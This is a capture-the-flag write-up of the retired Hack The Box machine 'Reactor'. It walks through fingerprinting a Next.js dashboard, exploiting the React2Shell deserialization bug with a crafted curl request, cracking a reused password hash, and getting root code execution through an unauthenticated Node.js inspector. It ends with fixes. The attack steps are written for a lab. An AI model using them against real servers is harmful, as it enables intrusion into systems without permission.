# Reactor — HackTheBox Writeup

**Platform:** Hack The Box · **OS:** Linux · **Difficulty:** Easy · Retired 03 Oct 2026

> Written from public sources after the machine retired — I did not record my own run of this box. Credit to [0xdf's Reactor walkthrough](https://0xdf.gitlab.io/2026/10/03/htb-reactor.html) for the research this write-up is based on. Flags are left out, per Hack The Box's rules. Replace the example IP `10.129.x.x` and listener address with your own.

---

## Summary

Reactor runs a nuclear-reactor monitoring dashboard built on Next.js. The front end leaks its React version in the JavaScript bundles, which turns out to be vulnerable to **React2Shell** (CVE-2025-55182), a pre-authentication deserialization bug in React Server Components that gives remote code execution. A SQLite database in the app folder holds a password that cracks and is reused for the `engineer` account. For root, a monitoring script runs as root with the Node.js inspector open on localhost; tunnelling to it runs code inside that root process.

| Stage | Technique |
|---|---|
| Foothold | React2Shell (CVE-2025-55182) → shell as `node` |
| User | SQLite hash cracked, reused by `engineer` |
| Root | Node.js `--inspect` debugger open as root |

---

## Recon

An `nmap` scan shows two ports: SSH (22) and HTTP on 3000.

```bash
nmap -p- --min-rate 10000 10.129.x.x
```

The HTTP response headers advertise Next.js (`X-Powered-By: Next.js`). The page is a static dashboard with no obvious input. Because Next.js uses code-defined routing, directory brute forcing finds only the JavaScript chunks it serves.

Pulling and beautifying those chunks exposes the build fingerprint:

```bash
for f in $(curl -s http://10.129.x.x:3000 | grep -oE '/_next/static/[^"\\]+\.js' | sort -u); do wget "http://10.129.x.x:3000$f"; done
npx js-beautify -r *.js
grep -Eoi 'version\s?[:=]\s*"[^"]*"' *
```

- Next.js **15.0.3**
- React **19.0.0-rc** (a release candidate in the vulnerable range)

## Foothold — React2Shell (CVE-2025-55182)

CVE-2025-55182, known as React2Shell, is a pre-authentication RCE (CVSS 10.0) in React Server Components. The server-function endpoint unsafely deserializes data from the request body. A crafted payload forges two internal React objects so the decoder ends up calling the JavaScript `Function` constructor on attacker-controlled text.

The payload is sent as a multipart body to any path, with a `Next-Action` header (the value does not matter — the decoder runs before React validates the action). The injected JavaScript reaches the module loader through `process.mainModule.require` and runs a command. A quick `ping` to your host confirms execution:

```bash
curl --max-time 1 -X POST http://10.129.x.x:3000/ \
  -H "Next-Action: x" \
  -H "Content-Type: multipart/form-data; boundary=----R2S" \
  --data-binary @body.txt
```

Swapping the command for a base64-encoded bash reverse shell returns a shell as `node`. (Encode the shell so the payload has no `+` or `/`, which can be mangled as form data — add spaces to the command until the base64 output is clean.)

Stabilise the shell:

```bash
script /dev/null -c bash
# Ctrl-Z, then:
stty raw -echo; fg
```

## User — reused database password

The app lives in `/opt/reactor-app`, which contains an unexpected `reactor.db` SQLite file (nothing on the site uses it). Its `users` table holds two MD5 hashes:

```bash
sqlite3 reactor.db
sqlite> select * from users;
```

Only `engineer`'s hash cracks (for example via CrackStation). It's an application password, but it was reused for the system account, so `su - engineer` works — and so does SSH. `user.txt` is in `engineer`'s home directory.

## Root — Node.js inspector open as root

`engineer` can't use `sudo`. A monitoring script runs as root with the Node.js debugger exposed:

```bash
ps auxww | grep worker.js
# root ... /usr/bin/node --inspect=127.0.0.1:9229 /opt/uptime-monitor/worker.js
```

The `--inspect` flag opens the Chrome DevTools Protocol over a WebSocket, with **no authentication** — anyone who can reach port 9229 runs code inside that root process. Tunnel to it over SSH (`-L 9229:localhost:9229`) and attach, either with Chromium's `chrome://inspect` or from the command line:

```bash
node inspect 127.0.0.1:9229
debug> exec("process.mainModule.require('child_process').execSync('id').toString()")
# uid=0(root)
```

From there, write your public key into root's `authorized_keys` and SSH in for `root.txt`. The port is reachable from the `node` user too, so this step can be reached straight from the foothold, skipping `engineer`.

## How to fix it

- Upgrade React and Next.js past the React2Shell fix.
- Don't ship databases or password hashes inside the web root, and never reuse application passwords for system accounts.
- Never run `node --inspect` in production; if you must debug, bind it to a Unix socket with access control, not an open TCP port.
